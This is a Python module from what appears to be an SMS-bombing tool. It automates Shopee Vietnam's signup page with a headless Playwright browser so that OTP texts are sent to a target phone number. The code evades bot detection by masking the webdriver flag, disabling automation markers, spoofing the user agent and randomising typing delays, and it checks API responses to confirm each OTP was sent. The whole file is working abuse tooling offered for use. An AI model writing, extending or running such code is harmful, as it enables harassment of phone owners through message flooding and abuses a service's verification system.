"""
Shopee VN OTP spammer — Browser automation with Playwright.
Uses Shopee REGISTER flow (not login) which sends OTP without password.
"""
import time
import random
from loguru import logger
from src.base import BaseSpammer

try:
    from playwright.sync_api import sync_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    HAS_PLAYWRIGHT = False


class ShopeeSpammer(BaseSpammer):
    name = "Shopee"
    country = "VN"

    # Register page sends OTP without needing password
    _REGISTER_URL = "https://shopee.vn/buyer/signup"

    @staticmethod
    def _format_phone(phone: str) -> str:
        if phone.startswith("+84"):
            return "0" + phone[3:]
        if phone.startswith("84") and len(phone) > 9:
            return "0" + phone[2:]
        return phone

    def send(self, phone: str) -> bool:
        if not HAS_PLAYWRIGHT:
            logger.debug(f"[{self.name}] Playwright not installed")
            return False

        formatted = self._format_phone(phone)
        try:
            with sync_playwright() as p:
                browser = p.chromium.launch(
                    headless=True,
                    args=[
                        "--no-sandbox",
                        "--disable-blink-features=AutomationControlled",
                        "--disable-dev-shm-usage",
                    ],
                )
                context = browser.new_context(
                    user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
                    locale="vi-VN",
                    viewport={"width": 1280, "height": 720},
                )
                context.add_init_script("""
                    Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                """)

                page = context.new_page()

                # Track if OTP API was called with real success
                otp_sent = False
                def on_response(response):
                    nonlocal otp_sent
                    url = response.url
                    if ("send_vcode" in url or "otp" in url.lower()) and response.status == 200:
                        try:
                            data = response.json()
                            # Shopee returns {"result": 0} on success
                            if data.get("result") == 0 or data.get("status") == "success":
                                otp_sent = True
                        except Exception:
                            # If can't parse JSON, fall back to URL match
                            if "send_vcode" in url:
                                otp_sent = True

                page.on("response", on_response)
                page.goto(self._REGISTER_URL, wait_until="domcontentloaded", timeout=20000)
                time.sleep(2)

                # Fill phone number
                phone_input = page.locator("input[type='tel'], input[name='phone'], input[placeholder*='Số điện thoại'], input[placeholder*='Phone']").first
                if phone_input.count() == 0:
                    # Fallback: try first text input
                    phone_input = page.locator("input[type='text']").first
                phone_input.click()
                for ch in formatted:
                    phone_input.press(ch)
                    time.sleep(random.uniform(0.04, 0.10))
                time.sleep(1)

                # Click next/register/send OTP button
                btn_selectors = [
                    "button:has-text('Tiếp theo')",
                    "button:has-text('Đăng ký')",
                    "button:has-text('TIẾP THEO')",
                    "button:has-text('Next')",
                    "button:has-text('Sign Up')",
                    "button[type='submit']",
                ]
                clicked = False
                for sel in btn_selectors:
                    btn = page.locator(sel).first
                    if btn.count() > 0 and btn.is_visible():
                        try:
                            btn.click(timeout=3000)
                            clicked = True
                            break
                        except Exception:
                            continue

                if not clicked:
                    browser.close()
                    return False

                # Wait for network response
                time.sleep(4)
                browser.close()
                return otp_sent

        except Exception as e:
            logger.debug(f"[{self.name}] Browser error: {e}")
            return False
